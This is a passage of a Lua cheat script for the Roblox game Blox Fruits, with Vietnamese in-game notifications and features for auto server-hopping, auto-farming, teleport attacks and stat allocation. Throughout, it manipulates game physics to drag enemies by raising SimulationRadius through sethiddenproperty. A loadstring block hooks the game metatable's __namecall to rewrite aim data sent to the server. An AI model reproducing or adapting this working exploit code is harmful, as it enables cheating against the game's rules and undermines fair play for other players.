						local sky = Lighting:FindFirstChild("Sky") or Lighting:FindFirstChild("FantasySky")

						if not sky then
							return ""
						end

						local moonTextureId = sky.MoonTextureId

						if not moonTextureId then
							return ""
						end

						return moonTextureId
					end

					return Getmoon()
				end)

				if not success2 then
					return false
				end

				local clockTime = Lighting.ClockTime

				if key == "Full Moon" then
					local selected = result2 == "http://www.roblox.com/asset/?id=9709149431"

					if not selected then
						return selected
					end

					local selected2 = clockTime <= 5

					if not selected2 then
						return clockTime > 18
					end

					return selected2
				else
					if key ~= "Near Full Moon" then
						return false
					end

					local selected = result2 == "http://www.roblox.com/asset/?id=9709149052"

					if not selected then
						local selected2 = result2 == "http://www.roblox.com/asset/?id=9709149431"

						if not selected2 then
							return selected2
						end

						local selected3 = clockTime > 12

						if not selected3 then
							return selected3
						end

						return clockTime <= 18
					end

					return selected
				end
			end

			local function fn15(key, list2)
				if key == "Server 4 Hours" then
					local locations = workspace:FindFirstChild("_WorldOrigin")
						and workspace._WorldOrigin:FindFirstChild("Locations")

					if not locations then
						return false
					end

					for _, child in ipairs(locations:GetChildren()) do
						local timeIn = child:GetAttribute("TimeIn")

						if type(timeIn) == "number" then
							local v13 = os.time() - timeIn
							local v14 = v13 >= 14280

							if not v14 then
								return v14
							end

							local v15 = v13 % 14400 >= 14280

							if not v15 then
								return v13 % 14400 < 600
							end

							return v15
						end
					end

					return false
				elseif
					key == "Berries"
					or key == "Pink Pig Berry"
					or key == "Red Cherry Berry"
					or key == "White Cloud Berry"
				then
					local ipairs = ipairs
					local CollectionService = game:GetService("CollectionService")
					local v13 = {
						["Pink Pig Berry"] = true,
						["Red Cherry Berry"] = true,
						["White Cloud Berry"] = true,
					}

					for _, v14 in ipairs(CollectionService:GetTagged("BerryBush")) do
						for _, attribute in pairs(v14:GetAttributes()) do
							if not v13[attribute] then
								continue
							end

							if key == "Berries" then
								return true
							end

							if table.find(list2, attribute) then
								return true
							end
						end
					end

					return false
				else
					if key ~= "Fruits" and not table.find(list2, "AllFruits") then
						if not v11[key] then
							if key ~= "Pirate Raid" then
								if not v12[key] then
									if key ~= "Full Moon" and key ~= "Near Full Moon" then
										if key ~= "Haki Colors" and key ~= "Legendary Swords" then
											return fn9(list2)
										end

										return fn13(key, list2)
									end

									return fn14(key)
								end

								return fn12(key)
							end

							return v117(true) ~= nil
						end

						return fn10(key)
					end

					return fn11()
				end
			end

			local function fn16(key, p, p2, p3): boolean
				window:Notify({
					Title = "Auto Hop",
					Content = "Đã tìm thấy " .. tostring(key) .. " trong server hiện tại",
					Duration = 4,
				})
				local v13

				while v9 and p2 == count and v10 == key do
					if fn15(key, p) then
						v13 = nil
					else
						v13 = v13 or tick()

						if p3 <= tick() - v13 then
							break
						end
					end

					task.wait(1)
				end

				if not v9 then
					return false
				end

				if p2 ~= count then
					return false
				end

				if v10 ~= key then
					return false
				end

				window:Notify({
					Title = "Auto Hop",
					Content = tostring(key) .. " đã hết, tiếp tục hop",
					Duration = 3,
				})
				return false
			end

			local function fn17(key, p)
				local v13 = targetsByName[key]

				if v13 then
					local v14 = key == "Pirate Raid" and 5 or key == "Fruits" and 5 or 3

					if not fn15(key, v13) then
						task.wait(v14)

						if not v9 then
							return true
						end

						if p ~= count then
							return true
						end

						if v10 ~= key then
							return true
						end

						if not fn15(key, v13) then
							local v15 = fn6(v13)

							for _, v16 in ipairs(v15) do
								local v17 = fn4(v16.jobId)

								if not v17 or v17 == "" or v17 == game.JobId or set[v17] then
									continue
								end

								set[v17] = true
								window:Notify({
									Title = "Auto Hop",
									Content = "Đang hop " .. tostring(key),
									Duration = 3,
								})
								task.wait(0.5)
								fn7(v17, true)
								window:Notify({
									Title = "Auto Hop",
									Content = "Server đầy/lỗi dịch chuyển, thử server khác",
									Duration = 3,
								})
							end

							if next(set) then
								set = {}
							end

							window:Notify({
								Title = "Auto Hop",
								Content = "Chưa tìm thấy server cho " .. tostring(key),
								Duration = 3,
							})
							return false
						end
					end

					return fn16(key, v13, p, v14)
				end

				v9 = false
				window:Notify({ Title = "Auto Hop", Content = "Chưa chọn sự kiện", Duration = 3 })
				return true
			end

			local tab = window:MakeTab({ Title = "Auto Hop" })
			tab:AddSection("Auto Hop")
			tab:AddDropdown({
				Name = "Select Event",
				Options = names,
				Flag = "SelectedAutoHopEvent",
				Callback = function(p)
					v10 = p
					set = {}
				end,
			})
			tab:AddToggle({
				Name = "Auto Hop Selected Event",
				Default = false,
				Flag = "AutoHopSelectedEvent",
				Callback = function(p)
					v9 = p
					count += 1
					set = {}
					local v13 = count

					if not p then
						return
					end

					task.spawn(function()
						task.wait(0.5)

						while v9 do
							if v13 ~= count then
								return
							end

							if fn17(v10, v13) then
								return
							end

							task.wait(5)
						end
					end)
				end,
			})

			for _, v13 in ipairs(v8) do
				if not v13.HideTab then
					fn8(v13.Name, v13.Section, v13.Targets)
				end
			end
		end
	end

	Players = workspace:FindFirstChild("Rocks")

	if Players then
		Players:Destroy()
	end

	if World1 or World2 or World3 then
		Players = game:GetService("Lighting")
		Players = Players:FindFirstChild("LightingLayers")

		if Players and Players:FindFirstChild("DarkFog") then
			Players.DarkFog:Destroy()
		end

		task.spawn(function()
			pcall(function()
				local Players2 = game:GetService("Players")
				local waterCFrame = Players2.LocalPlayer.PlayerScripts:WaitForChild("WaterCFrame", 3)

				if not waterCFrame then
					return
				end

				waterCFrame.Disabled = true
			end)
		end)
	end

	local v6 = {}
	v6.__index = v6

	function v6.Alive(instance)
		local humanoid = instance and instance:FindFirstChild("Humanoid")

		if not humanoid then
			return humanoid
		end

		return humanoid.Health > 0
	end

	function v6.GetM1Fruit(instance)
		if not instance then
			return
		end

		local v7 = instance:FindFirstChildOfClass("Tool")

		if not v7 or v7.ToolTip ~= "Blox Fruit" then
			local backpack = plr:FindFirstChild("Backpack")

			if backpack then
				v7 = nil

				for _, tool in ipairs(backpack:GetChildren()) do
					if tool:IsA("Tool") and tool.ToolTip == "Blox Fruit" then
						v7 = tool
						break
					end
				end
			else
				v7 = nil
			end
		end

		if not v7 then
			return
		end

		if not string.find(string.lower(v7.Name), "light") and not string.find(string.lower(v7.Name), "ice") then
			local leftClickRemote = v7:FindFirstChild("LeftClickRemote")

			if not leftClickRemote then
				return
			end

			if not leftClickRemote:IsA("RemoteEvent") then
				return
			end

			return v7, false
		end

		return v7, true
	end

	function v6.Kill(instance, p, position, p2, p3)
		if not (instance and p) then
			return
		end

		local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")
		local humanoid = instance:FindFirstChild("Humanoid")

		if not (humanoidRootPart and humanoid) then
			return
		end

		if humanoid.Health <= 0 then
			return
		else
			task.wait()
			EquipWeapon(_G.SelectWeapon)
			local tool = plr.Character and plr.Character:FindFirstChildOfClass("Tool")
			local toolTip = tool and tool.ToolTip or ""
			local v7, v8

			if toolTip == "Blox Fruit" or _G.Seriality and _G.MagicFastFruit then
				v7, v8 = v6.GetM1Fruit(plr.Character)
			end

			local v9

			if v8 then
				v9 = not v8
			else
				v9 = toolTip == "Blox Fruit" or _G.Seriality and _G.MagicFastFruit and v7 ~= nil
			end

			local y = p2 or _G.FarmHeight
			local v10 = typeof(position) == "CFrame" and position
				or typeof(position) == "Vector3" and CFrame.new(position)
				or humanoidRootPart.CFrame
			local v11 = p3 or _tp
			PosMon = v10.Position

			if v9 then
				v11(v10 * CFrame.new(0, 10, 0) * CFrame.Angles(0, 1.5707963267948966, 0))
			else
				v11(v10 * CFrame.new(0, y, 0) * CFrame.Angles(0, 3.141592653589793, 0))
			end

			if not RandomCFrame then
				return
			end

			local y2 = v9 and 20 or y
			local ipairs = ipairs
			local cframe = CFrame.new(0, y2, 25)
			local cframe2 = CFrame.new(25, y2, 0)
			local cframe3 = CFrame.new(-25, y2, 0)
			local cframe4 = CFrame.new(0, y2, 25)
			local newCFrame = CFrame.new
			local v12 = table.pack(newCFrame(-25, y2, 0))
			local v13 = { cframe, cframe2, cframe3, cframe4 }
			table.move(v12, 1, v12.n, 5, v13)

			for _, v14 in ipairs(v13) do
				task.wait(0.5)

				if humanoid.Health > 0 then
					v11(v10 * v14)
				end
			end
		end
	end

	v6.SeaSkillEffects = setmetatable({}, { __mode = "k" })
	v6.SeaSkillDodgeUntil = 0

	function v6.KillSea(instance, terrorShark)
		if not (instance and terrorShark) then
			return
		end

		local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")

		if not humanoidRootPart then
			return
		end

		if not instance:GetAttribute("Locked") then
			instance:SetAttribute("Locked", humanoidRootPart.CFrame)
		end

		if _G.SelectWeapon and type(EquipWeapon) == "function" then
			EquipWeapon(_G.SelectWeapon)
		end

		local character = game.Players.LocalPlayer.Character
		local tool = character and character:FindFirstChildOfClass("Tool")
		local toolTip = tool and tool.ToolTip or ""
		local v7, v8

		if toolTip == "Blox Fruit" or _G.Seriality and _G.MagicFastFruit then
			v7, v8 = v6.GetM1Fruit(character)
		end

		local v9

		if v8 then
			v9 = not v8
		else
			v9 = toolTip == "Blox Fruit" or _G.Seriality and _G.MagicFastFruit and v7 ~= nil
		end

		local now = tick()

		if workspace:FindFirstChild("_WorldOrigin") then
			for _, child in ipairs(workspace._WorldOrigin:GetChildren()) do
				if not (child.Name == "ChargeUp" or child.Name == "SpinSlash") or v6.SeaSkillEffects[child] then
					continue
				end

				v6.SeaSkillEffects[child] = true
				v6.SeaSkillDodgeUntil = now + 1.25
			end
		end

		local v10 = now < v6.SeaSkillDodgeUntil

		if v9 then
			_tp(humanoidRootPart.CFrame * CFrame.new(0, 10, 0) * CFrame.Angles(0, 1.5707963267948966, 0))
		elseif v10 then
			_tp(instance:GetPivot() * CFrame.new(0, 200, 0))
		else
			_tp(humanoidRootPart.CFrame * CFrame.new(0, _G.FarmHeight, 0))
		end
	end

	function v6.Sword(instance, p, p2)
		if not (instance and p) then
			return
		end

		local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")
		local humanoid = instance:FindFirstChild("Humanoid")

		if not (humanoidRootPart and humanoid) then
			return
		end

		if humanoid.Health <= 0 then
			return
		else
			if not instance:GetAttribute("Locked") then
				instance:SetAttribute("Locked", humanoidRootPart.CFrame)
			end

			PosMon = instance:GetAttribute("Locked").Position + Vector3.new(0, 3, 0)
			task.wait(Sec)
			local v7

			if p2 then
				v7 = EquipWeapon
			else
				v7 = weaponSc
				p2 = "Sword"
			end

			v7(p2)

			if not humanoidRootPart.Parent then
				return
			end

			_tp(humanoidRootPart.CFrame * CFrame.new(0, 30, 0))

			if not RandomCFrame then
				return
			end

			local ipairs = ipairs
			local cframe = CFrame.new(0, 30, 25)
			local cframe2 = CFrame.new(25, 30, 0)
			local cframe3 = CFrame.new(-25, 30, 0)
			local cframe4 = CFrame.new(0, 30, 25)
			local newCFrame = CFrame.new
			local v8 = table.pack(newCFrame(-25, 30, 0))
			local v9 = { cframe, cframe2, cframe3, cframe4 }
			table.move(v8, 1, v8.n, 5, v9)

			for _, v10 in ipairs(v9) do
				task.wait(Sec)
				_tp(humanoidRootPart.CFrame * v10)
			end
		end
	end

	function v6.Mas(instance, p)
		if not (instance and p) then
			return
		end

		local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")
		local humanoid = instance:FindFirstChild("Humanoid")

		if not (humanoidRootPart and humanoid) then
			return
		end

		if humanoid.Health <= 0 then
			return
		end

		if not instance:GetAttribute("Locked") then
			instance:SetAttribute("Locked", humanoidRootPart.CFrame)
		end

		local v7 = humanoid.Health / humanoid.MaxHealth * 100 <= _G.MasteryHealthPercent
		local position = instance:GetAttribute("Locked").Position
		local v8 = if v7 then Vector3.new(0, 20, 0) else Vector3.new(0, 3, 0)
		PosMon = position + v8
		task.wait(0.1)

		if not humanoidRootPart.Parent then
			return
		end

		if v7 then
			weaponSc("Blox Fruit")
			_tp(humanoidRootPart.CFrame * CFrame.new(0, 20, 0))
			UseGlobalSkills("Blox Fruit")
		else
			weaponSc("Melee")
			_tp(humanoidRootPart.CFrame * CFrame.new(0, 30, 0))
		end
	end

	function v6.Masgun(instance, p)
		if not (instance and p) then
			return
		end

		local humanoidRootPart = instance:FindFirstChild("HumanoidRootPart")
		local humanoid = instance:FindFirstChild("Humanoid")

		if not (humanoidRootPart and humanoid) then
			return
		end

		if humanoid.Health <= 0 then
			return
		end

		if not instance:GetAttribute("Locked") then
			instance:SetAttribute("Locked", humanoidRootPart.CFrame)
		end

		local v7 = humanoid.Health / humanoid.MaxHealth * 100 <= _G.MasteryHealthPercent
		PosMon = instance:GetAttribute("Locked").Position + Vector3.new(0, 3, 0)
		task.wait(0.1)

		if not humanoidRootPart.Parent then
			return
		end

		if v7 then
			weaponSc("Gun")
			_tp(humanoidRootPart.CFrame * CFrame.new(0, 35, 8))
			UseGlobalSkills("Gun")
		else
			weaponSc("Melee")
			_tp(humanoidRootPart.CFrame * CFrame.new(0, 30, 0))
		end
	end

	function CheckCakePrinceSkill(): boolean
		local character = plr.Character
		local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

		if not humanoidRootPart then
			return false
		end

		for _, part in ipairs(workspace._WorldOrigin:GetChildren()) do
			if
				(part.Name == "Ring" or part.Name == "Fist")
				and part:IsA("BasePart")
				and (part.Position - humanoidRootPart.Position).Magnitude < 300
			then
				return true
			end
		end

		return false
	end

	function statsSetings(p, p2)
		if p == "Melee" then
			if plr.Data.Points.Value ~= 0 then
				replicated.Remotes.CommF_:InvokeServer("AddPoint", "Melee", p2)
			end
		elseif p == "Defense" then
			if plr.Data.Points.Value ~= 0 then
				replicated.Remotes.CommF_:InvokeServer("AddPoint", "Defense", p2)
			end
		elseif p == "Sword" then
			if plr.Data.Points.Value ~= 0 then
				replicated.Remotes.CommF_:InvokeServer("AddPoint", "Sword", p2)
			end
		elseif p == "Gun" then
			if plr.Data.Points.Value ~= 0 then
				replicated.Remotes.CommF_:InvokeServer("AddPoint", "Gun", p2)
			end
		else
			if p ~= "Devil" then
				return
			end

			if plr.Data.Points.Value ~= 0 then
				replicated.Remotes.CommF_:InvokeServer("AddPoint", "Demon Fruit", p2)
			end
		end
	end

	local v7 = {}

	if Boss then
		Players = #Boss
		v2 = 1

		if v2 <= Players then
			callback2 = 1

			repeat
				v7[Boss[v2]] = true
				v2 += callback2
			until not (v2 <= Players)
		end
	end

	local v8 = 0
	local v14 = 0

	function BringEnemy(p, p2)
		if _B then
			if not v6.Alive(plr.Character) then
				return
			end

			local v9 = p or PosMon

			if typeof(v9) == "CFrame" then
				v9 = v9.Position
			end

			if typeof(v9) ~= "Vector3" then
				return
			end

			if not plr.Character then
				return
			end

			if not plr.Character:FindFirstChild("HumanoidRootPart") then
				return
			end

			local now = tick()

			if now - v14 < 0.2 then
				return
			else
				v14 = now

				if sethiddenproperty and now - v8 >= 1 then
					v8 = now
					pcall(sethiddenproperty, plr, "SimulationRadius", 2000)
				end

				local bringRange = _G.BringRange or 0
				local mobM = _G.MobM or 0
				local count = 0

				for _, child in ipairs(workspace.Enemies:GetChildren()) do
					local humanoid = child:FindFirstChildOfClass("Humanoid")
					local humanoidRootPart = child:FindFirstChild("HumanoidRootPart")

					if not (humanoid and humanoidRootPart) then
						continue
					end

					local dutditattach = humanoidRootPart:FindFirstChild("dutditattach")
					local v10 = humanoid.Health <= 0
					local magnitude = (humanoidRootPart.Position - v9).Magnitude

					if
						not v7[child.Name]
						and (not p2 or p2[child.Name])
						and not v10
						and not (bringRange < magnitude or mobM <= count)
					then
						local v11 = humanoidRootPart.ReceiveAge == 0 and not humanoidRootPart.Anchored

						if isnetworkowner then
							local success, result = pcall(isnetworkowner, humanoidRootPart)

							if success and result == true then
								v11 = not humanoidRootPart.Anchored
							end
						end

						if v11 then
							count += 1

							if not dutditattach then
								local walkSpeed = humanoid.WalkSpeed
								local jumpPower = humanoid.JumpPower
								local autoRotate = humanoid.AutoRotate
								local platformStand = humanoid.PlatformStand
								local canCollidesByPart = {}

								for _, part in ipairs(child:GetChildren()) do
									if part:IsA("BasePart") then
										canCollidesByPart[part] = part.CanCollide
									end
								end

								dutditattach = Instance.new("Attachment")
								dutditattach.Name = "dutditattach"
								dutditattach.Parent = humanoidRootPart
								dutditattach:SetAttribute(
									"SavedOffset",
									Vector3.new(math.random(-3, 3), 0, math.random(-3, 3))
								)
								dutditattach.Destroying:Connect(function()
									if humanoid.Parent and humanoid.Health > 0 then
										humanoid.WalkSpeed = walkSpeed
										humanoid.JumpPower = jumpPower
										humanoid.AutoRotate = autoRotate
										humanoid.PlatformStand = platformStand
									end

									for k, canCollide in pairs(canCollidesByPart) do
										if k.Parent then
											k.CanCollide = canCollide
										end
									end
								end)
							end

							for _, part in ipairs(child:GetChildren()) do
								if part:IsA("BasePart") and part.CanCollide then
									part.CanCollide = false
								end
							end

							humanoid.WalkSpeed = 0
							humanoid.JumpPower = 0
							humanoid.AutoRotate = false

							if not humanoid.PlatformStand then
								humanoid.PlatformStand = true
							end

							Vector3.new(0, 0, 0)
							humanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
							humanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)

							if dutditattach:FindFirstChild("dutditaglin") then
								local dutditaglin = dutditattach:FindFirstChild("dutditaglin")

								if dutditaglin then
									local position = v9 + (dutditattach:GetAttribute("SavedOffset") or Vector3.new(0, 0, 0))

									if (dutditaglin.Position - position).Magnitude > 0.1 then
										dutditaglin.Position = position
									end
								end
							else
								local dutditaglin = Instance.new("AlignPosition")
								local oneAttachment = Enum.PositionAlignmentMode.OneAttachment
								local position = v9 + dutditattach:GetAttribute("SavedOffset")
								dutditaglin.Name = "dutditaglin"
								dutditaglin.Attachment0 = dutditattach
								dutditaglin.Mode = oneAttachment
								dutditaglin.MaxForce = 1000000
								dutditaglin.MaxVelocity = 350
								dutditaglin.Responsiveness = 40
								dutditaglin.Position = position
								dutditaglin.Parent = dutditattach
								local dutditorient = Instance.new("AlignOrientation")
								local oneAttachment2 = Enum.OrientationAlignmentMode.OneAttachment
								local cframe = CFrame.new()
								dutditorient.Name = "dutditorient"
								dutditorient.Attachment0 = dutditattach
								dutditorient.Mode = oneAttachment2
								dutditorient.MaxTorque = 1000000
								dutditorient.Responsiveness = 40
								dutditorient.CFrame = cframe
								dutditorient.Parent = dutditattach
							end

							continue
						end
					end

					if dutditattach then
						dutditattach:Destroy()
					end
				end
			end
		else
			for _, child in ipairs(workspace.Enemies:GetChildren()) do
				local humanoidRootPart = child:FindFirstChild("HumanoidRootPart")
				local dutditattach = humanoidRootPart and humanoidRootPart:FindFirstChild("dutditattach")

				if dutditattach then
					dutditattach:Destroy()
				end
			end
		end
	end

	function Useskills(key, key2)
		if ({ Melee = true, Sword = true, ["Blox Fruit"] = true, Gun = true })[key] then
			weaponSc(key)
			local v9 = Enum.KeyCode[key2]

			if not v9 then
				return
			end

			local v10 = tonumber(_G.GlobalSkillHold and _G.GlobalSkillHold[key2]) or 0.01
			task.spawn(function()
				local vim1_2 = vim1
				local game2 = game
				vim1_2:SendKeyEvent(true, v9, false, game2)
				task.wait(v10)
				local vim1 = vim1
				local game = game
				vim1:SendKeyEvent(false, v9, false, game)
			end)
		else
			if key ~= "nil" then
				return
			end

			if key2 ~= "Y" then
				return
			end

			task.spawn(function()
				vim1:SendKeyEvent(true, Enum.KeyCode.Y, false, game)
				task.wait(0.01)
				vim1:SendKeyEvent(false, Enum.KeyCode.Y, false, game)
			end)
		end
	end

	loadstring("local gg = getrawmetatable(game)\nlocal hookEnvironment = getgenv()\nlocal old, isRealExecutor = gg.__namecall, type(identifyexecutor)==\"function\" and tostring(identifyexecutor()):lower()==\"real\"\nif isRealExecutor then old=function(self, ...) return self[getnamecallmethod()](self, ...) end end\nif isRealExecutor or not getgenv().RealKidOriginalNamecall then\n    getgenv().RealKidOriginalNamecall = old\nend\nsetreadonly(gg, false)\nlocal function handler(self, ...)\n    local method = getnamecallmethod()\n    local args = {...}\n    local aim = hookEnvironment.Mousepos\n    if method == \"FireServer\" and self.Name == \"RemoteEvent\" and aim and tostring(aim.X) ~= \"nan\"\n        and (((_G.AutoFarmGeneral or _G.FarmTyrant or _G.AutoFarmNear) and (_G.FarmMastery_G or _G.FarmMastery_Dev)) or\n            _G.FarmBlazeEM or _G.Prehis_Skills or\n            _G.SeaBeast1 or _G.FishBoat or _G.PGB or _G.Leviathan1 or _G.AutoTrialRace or _G.Defeating or\n            _G.Auto_RaceV3 or _G.AimMethod) then\n        if #args == 1 and typeof(args[1]) == \"Vector3\" then\n            args[1] = aim.Position\n            return old(self, unpack(args))\n        elseif #args == 1 and typeof(args[1]) == \"CFrame\" then\n            args[1] = aim\n            return old(self, unpack(args))\n        end\n    end\n    return old(self, ...)\nend\ngg.__namecall = isRealExecutor and handler or newcclosure(handler)\nsetreadonly(gg, true)\n")()

	function GetConnectionEnemies(list, p)
		local character = plr.Character
		local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

		if not humanoidRootPart then
			return nil
		end

		local position = humanoidRootPart.Position
		local v9 = typeof(list) == "table"
		local v10 = 1 / 0
		local v11

		for _, model in ipairs(Enemies:GetChildren()) do
			if not model:IsA("Model") then
				continue
			end

			if not (v9 and table.find(list, model.Name)) then
				local v12 = not v9 and model.Name == list

				if not v12 then
					continue
				end
			end

			local humanoidRootPart2 = model:FindFirstChild("HumanoidRootPart")
			local humanoid = model:FindFirstChild("Humanoid")

			if not (humanoidRootPart2 and humanoid and humanoid.Health > 0) then
				continue
			end

			local magnitude = (humanoidRootPart2.Position - position).Magnitude

			if not (magnitude < v10) then
				continue
			end

			v11 = model
			v10 = magnitude
		end

		local v12 = not v11 and not p

		if v12 then
			for _, model in ipairs(replicated:GetChildren()) do
				if not model:IsA("Model") then
					continue
				end

				if not (v9 and table.find(list, model.Name)) then
					local v13 = not v9 and model.Name == list

					if not v13 then
						continue
					end
				end

				local humanoidRootPart2 = model:FindFirstChild("HumanoidRootPart")
				local humanoid = model:FindFirstChild("Humanoid")

				if humanoidRootPart2 and humanoid and humanoid.Health > 0 then
					return model
				end
			end
		end

		return v11
	end

	function LowCpu()
		local workspace = workspace
		local Lighting = game:GetService("Lighting")
		local terrain = workspace.Terrain
		terrain.WaterWaveSize = 0
		terrain.WaterWaveSpeed = 0
		terrain.WaterReflectance = 0
		terrain.WaterTransparency = 0
		Lighting.GlobalShadows = false
		Lighting.Brightness = 0
		local settings = settings()
		settings.Rendering.QualityLevel = "Level01"

		local function fn(instance)
			if instance:IsA("BasePart") and not instance:IsA("Terrain") then
				instance.Material = "Plastic"
				instance.Reflectance = 0

				if instance:IsA("MeshPart") then
					instance.TextureID = ""
				end
			elseif instance:IsA("Decal") or instance:IsA("Texture") then
				instance.Transparency = 1
			elseif instance:IsA("ParticleEmitter") then
				instance.Lifetime = NumberRange.new(0)
				instance.Rate = 0
				instance:Clear()
			elseif instance:IsA("Beam") or instance:IsA("Trail") then
				instance.Transparency = NumberSequence.new(1)

				if instance:IsA("Trail") then
					instance.Lifetime = 0
					instance:Clear()
				end
			elseif instance:IsA("Explosion") then
				instance.BlastPressure = 1
				instance.BlastRadius = 1
			elseif
				instance:IsA("Fire")
				or instance:IsA("SpotLight")
				or instance:IsA("Smoke")
				or instance:IsA("Sparkles")
			then
				instance.Enabled = false
			end
		end

		for _, descendant in ipairs(game:GetDescendants()) do
			pcall(fn, descendant)
		end

		if getgenv().RealKidLowCpuConnection then
			getgenv().RealKidLowCpuConnection:Disconnect()
		end

		local fn67
		fn67 = fn
		local descendantAddedConnection = game.DescendantAdded:Connect(function(descendant)
			task.defer(pcall, fn67, descendant)
		end)
		local getgenv = getgenv()
		getgenv.RealKidLowCpuConnection = descendantAddedConnection

		for _, postEffect in ipairs(Lighting:GetChildren()) do
			if postEffect:IsA("PostEffect") then
				postEffect.Enabled = false
			end
		end
	end

	local function v15()
		local character = plr.Character
		return if not character then character else character:FindFirstChild("HumanoidRootPart")
	end

	function CheckBoat()
		local v9 = v15()

		if not v9 then
			return nil
		end

		local v10 = 7000
		local v11

		for _, child in pairs(workspace.Boats:GetChildren()) do
			local vehicleSeat = child:FindFirstChildWhichIsA("VehicleSeat")

			if not vehicleSeat then
				continue
			end

			local magnitude = (v9.Position - vehicleSeat.Position).Magnitude

			if not (magnitude <= 3000) then
				continue
			end

			if _G.TargetBoatOwner == "My Boat" then
				if child:FindFirstChild("Owner") and child.Owner.Value and tostring(child.Owner.Value) == plr.Name then
					return child
				end
			elseif _G.TargetBoatOwner == "Nearest Boat" and magnitude < v10 then
				v11 = child
				v10 = magnitude
			end
		end

		if _G.TargetBoatOwner ~= "Nearest Boat" then
			return nil
		end

		return v11
	end

	function CheckEnemiesBoat(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "FishBoat"
				and child:FindFirstChild("Health")
				and child.Health.Value > 0
				and child:FindFirstChild("Engine")
				and (child.Engine.Position - v9.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckPirateGrandBrigade(value, name): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			local v10 = child.Name == "PirateGrandBrigade" or child.Name == "PirateBrigade"

			if v10 then
				if name then
					v10 = child.Name == name
				else
					v10 = not name
				end
			end

			if
				v10
				and child:FindFirstChild("Health")
				and child.Health.Value > 0
				and child:FindFirstChild("Engine")
				and (child.Engine.Position - v9.Position).Magnitude <= (value or 1200)
			then
				return true
			end
		end

		return false
	end

	function CheckShark(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "Shark"
				and v6.Alive(child)
				and child:FindFirstChild("HumanoidRootPart")
				and (child.HumanoidRootPart.Position - v9.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckTerrorShark(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "Terrorshark"
				and v6.Alive(child)
				and child:FindFirstChild("HumanoidRootPart")
				and (child.HumanoidRootPart.Position - v9.Position).Magnitude <= 1600
			then
				return true
			end
		end

		return false
	end

	function CheckPiranha(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "Piranha"
				and v6.Alive(child)
				and child:FindFirstChild("HumanoidRootPart")
				and (child.HumanoidRootPart.Position - v9.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckFishCrew(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "Fish Crew Member"
				and v6.Alive(child)
				and child:FindFirstChild("HumanoidRootPart")
				and (child.HumanoidRootPart.Position - v9.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckHauntedCrew(): boolean
		local v9 = v15()

		if not v9 then
			return false
		end

		for _, child in pairs(workspace.Enemies:GetChildren()) do
			if
				child.Name == "Haunted Crew Member"
				and v6.Alive(child)
				and child:FindFirstChild("HumanoidRootPart")
				and (child.HumanoidRootPart.Position - v9.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckSeaBeast(): boolean
		local character = game.Players.LocalPlayer.Character

		if not character then
			return false
		end

		if not character:FindFirstChild("HumanoidRootPart") then
			return false
		end

		local humanoidRootPart = character.HumanoidRootPart

		for _, child in pairs(workspace.SeaBeasts:GetChildren()) do
			if
				child.Name == "SeaBeast1"
				and child:FindFirstChild("HumanoidRootPart")
				and child:FindFirstChild("Health")
				and child.Health.Value > 0
				and (child.HumanoidRootPart.Position - humanoidRootPart.Position).Magnitude <= 1200
			then
				return true
			end
		end

		return false
	end

	function CheckFrozenDimension(): boolean
		local locations = workspace._WorldOrigin.Locations

		if not locations then
			return false
		end

		if not locations:FindFirstChild("Frozen Dimension") then
			return false
		end

		return true
	end

	function collectFruits(p)
		if not p then
			return
		end

		local character = plr.Character

		for _, child in pairs(workspace:GetChildren()) do
			if string.find(child.Name, "Fruit") then
				child.Handle.CFrame = character.HumanoidRootPart.CFrame
			end
		end
	end

	function Getmoon()
		if not World1 and not World2 then
			if not World3 then
				return
			end

			return Lighting.Sky.MoonTextureId
		end

		return Lighting.FantasySky.MoonTextureId
	end

	function DropFruits()
		for _, v9 in next, plr.Backpack:GetChildren() do
			if not string.find(v9.Name, "Fruit") then
				continue
			end

			EquipWeapon(v9.Name)
			task.wait(0.1)

			if plr.PlayerGui.Main.Dialogue.Visible == true then
				plr.PlayerGui.Main.Dialogue.Visible = false
			end

			EquipWeapon(v9.Name)
			plr.Character:FindFirstChild(v9.Name).EatRemote:InvokeServer("Drop")
		end

		for _, child in pairs(plr.Character:GetChildren()) do
			if not string.find(child.Name, "Fruit") then
				continue
			end

			EquipWeapon(child.Name)
			task.wait(0.1)

			if plr.PlayerGui.Main.Dialogue.Visible == true then
				plr.PlayerGui.Main.Dialogue.Visible = false
			end

			EquipWeapon(child.Name)
			plr.Character:FindFirstChild(child.Name).EatRemote:InvokeServer("Drop")
		end
	end

	function GetBP(childName)
		local child = plr.Backpack:FindFirstChild(childName)
		return if not child then plr.Character:FindFirstChild(childName) else child
	end

	function GetInventoryByType(key)
		GetInventory()
		local realKidInventoryCache = getgenv().RealKidInventoryCache
		return type(realKidInventoryCache) == "table"
			and type(realKidInventoryCache.ByType) == "table"
			and realKidInventoryCache.ByType[key]
			or {}
	end

	function GetIn(key): boolean
		if not GetBP(key) then
			GetInventory()
			local realKidInventoryCache = getgenv().RealKidInventoryCache
			return type(realKidInventoryCache) == "table"
				and type(realKidInventoryCache.ByName) == "table"
				and realKidInventoryCache.ByName[key] ~= nil
				or false
		end

